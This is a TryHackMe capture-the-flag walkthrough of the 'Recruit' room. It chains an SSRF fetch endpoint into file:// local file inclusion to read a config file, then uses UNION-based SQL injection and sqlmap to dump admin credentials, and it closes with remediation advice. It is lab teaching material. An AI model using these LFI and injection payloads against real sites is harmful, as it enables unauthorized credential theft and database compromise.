# TryHackMe — Recruit

A walkthrough of the **Recruit** room. The attack chains several web
vulnerabilities together: **SSRF → LFI → config leak → SQL injection →
admin takeover**.

> **Note:** flags and credentials are redacted in screenshots and text, in line
> with TryHackMe's rules. This write-up explains the *method*, not the answers.

---

## Summary

| Phase | Finding |
|---|---|
| Recon | SSH (22), DNS (53), HTTP (80) — Apache / PHP site "Recruit" |
| Enumeration | `/file.php?cv=<URL>` fetch endpoint, `/mail/mail.log`, login + API pages |
| Exploitation | `http://` filtered → `file://` LFI → read `config.php` → HR password |
| Privilege escalation | SQL injection in the dashboard search → dump admin credentials |
| Result | HR flag + Admin flag |

---

## 1. Recon

A standard scan with default scripts and version detection:

```bash
nmap -sC -sV -Pn <target-ip>
```

![Nmap scan](images/01-nmap-scan.png)

Three open ports:

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu |
| 53/tcp | DNS | ISC BIND 9.16.1 |
| 80/tcp | HTTP | Apache httpd 2.4.41 |

Notable from the scripts: the site is PHP (`PHPSESSID` cookie), the cookie is
missing the `HttpOnly` flag, and DNS being open on a web box is unusual.

---

## 2. Enumeration

The site on port 80 is a "Recruit" portal with a login form and an **Access API**
link.

![Recruit login](images/02-recruit-login.png)

The API page (`api.php`) is a FAQ, and one entry gives away a fetch endpoint:

> *"You can fetch a candidate CV using the following endpoint: `/file.php?cv=<URL>`"*

![API FAQ exposing file endpoint](images/03-api-faq-file-endpoint.png)

A server that fetches a user-supplied URL is a classic **SSRF** candidate.

Directory brute-forcing with Gobuster:

```bash
gobuster dir -u http://<target-ip>/ -w /usr/share/wordlists/dirb/common.txt
```

![Gobuster results](images/04-gobuster-results.png)

Interesting paths: `/index.php`, `/api.php`, `/file.php`, `/mail`, `/phpmyadmin`,
`/server-status` (403). Browsing to `/mail/mail.log` reveals an internal email:

![mail.log](images/05-maillog-config-creds.png)

Key intel from the email:
- HR login **username: `hr`**
- HR credentials are stored in the app config file **`config.php`**
- Admin credentials are **not** in files — they live in the **database**

---

## 3. Exploitation — SSRF → LFI → config leak

Pointing the fetch endpoint at an internal `http://` URL is rejected:

```
http://<target-ip>/file.php?cv=http://127.0.0.1/server-status
→ "Only local files are allowed"
```

![http scheme blocked](images/06-ssrf-http-blocked.png)

The wording — *"local files"* — is the hint: `http://` is filtered, but the
`file://` scheme is allowed. That turns the SSRF into a **Local File Inclusion
(LFI)**. Reading the config file the email mentioned:

```
http://<target-ip>/file.php?cv=file:///var/www/html/config.php
```

![config.php read via LFI](images/07-config-php-hr-password.png)

The raw PHP source leaks the HR password (redacted here). Combined with the
username from `mail.log`, we have working HR credentials.

Logging in as `hr` lands on the candidate dashboard, which shows the **HR flag**:

![HR dashboard and flag](images/08-dashboard-hr-flag.png)

---

## 4. Privilege escalation — SQL injection → admin

The dashboard has a **"Search candidate name"** box. Per `mail.log`, the admin
credentials live in the database, so this search — which queries the DB — is the
path to them.

### Confirming the injection

A single `'` throws a MySQL error:

```
' → You have an error in your SQL syntax ... near '%'' at line 1
```

![Single quote → SQL error](images/09-sqli-quote-error.png)

The `%''` in the error shows the input lands inside a `LIKE '%<search>%'` clause.
So we break out with `'`, and comment the trailing `%'` with `-- -`.

### Option A — Manual (UNION-based)

```sql
-- 1. column count (table has 4 columns; 3 errors, 4 works)
' UNION SELECT 1,2,3,4-- -
```

![4 columns works](images/10-union-4-columns.png)

```sql
-- 2. current database
' UNION SELECT 1,database(),3,4-- -        -- → recruit_db
```

![database() = recruit_db](images/11-union-database.png)

```sql
-- 3. tables in the database
' UNION SELECT 1,group_concat(table_name),3,4
  FROM information_schema.tables WHERE table_schema=database()-- -   -- → candidates, users
```

![tables: candidates, users](images/12-union-tables.png)

```sql
-- 4. dump the users table
' UNION SELECT 1,group_concat(password,0x3a,username),3,4 FROM users-- -
```

![users dump](images/13-union-users-dump.png)

This returns the admin account's `password:username` (redacted). `0x3a` is a hex
colon used as a separator so quotes don't break the query.

### Login as admin → Admin flag

Logging in with the dumped credentials reaches the **admin** dashboard, which adds
Approve/Reject actions and shows the **Admin flag**:

![Admin dashboard and flag](images/14-admin-flag.png)

### Option B — Automated (sqlmap)

The endpoint is authenticated, so the easiest approach is to save the request
from Burp (`Copy to file` → `request.txt`) — it carries the `PHPSESSID` cookie —
and point sqlmap at it.

```bash
# enumerate databases
sqlmap -r request.txt -p search --batch --dbms=mysql --dbs
```

sqlmap confirms the `search` parameter is injectable by **all four** techniques
(boolean-based, error-based, time-based, UNION) and lists the databases:

![sqlmap --dbs and techniques](images/15-sqlmap-dbs.png)

```bash
# tables in recruit_db
sqlmap -r request.txt -p search --batch -D recruit_db --tables
```

![sqlmap tables](images/16-sqlmap-tables.png)

```bash
# dump the users table
sqlmap -r request.txt -p search --batch -D recruit_db -T users --dump
```

![sqlmap users dump](images/17-sqlmap-users-dump.png)

Same admin credentials as the manual method — sqlmap just gets there faster and
saves the result to a CSV.

---

## 5. Lessons learned

- **Error messages are a roadmap.** `Only local files are allowed` told me
  `http://` was filtered but `file://` was allowed — SSRF became LFI.
- **Chained low-severity bugs = full compromise.** LFI → config leak → HR login →
  SQLi → admin creds. No single bug was game-over alone.
- **SQLi context matters.** The payload had to fit a `LIKE '%...%'` clause; the
  error revealed that context.
- **`-- -` over `-- `.** A trailing space after `--` gets stripped in the URL and
  breaks the comment.
- **`table_schema` ≠ `table_name`** when querying `information_schema`.
- **Manual first, then automate.** Hand-building the UNION injection built the
  understanding; sqlmap confirmed it in seconds.

## 6. Remediation

- **SSRF/LFI:** don't fetch user-supplied URLs; if required, use a strict
  allowlist and block the `file://` scheme and internal hosts.
- **Secrets:** never store passwords in source in plaintext; use env vars / a
  secrets manager, and never expose source through a file-read endpoint.
- **SQLi:** use parameterized queries / prepared statements, not string
  concatenation.
- **Error handling:** don't return raw SQL errors to users.
- **Least privilege:** the app DB user shouldn't read `information_schema` freely
  or reach other databases.
- **Cookies:** set `HttpOnly` and `SameSite` on the session cookie.
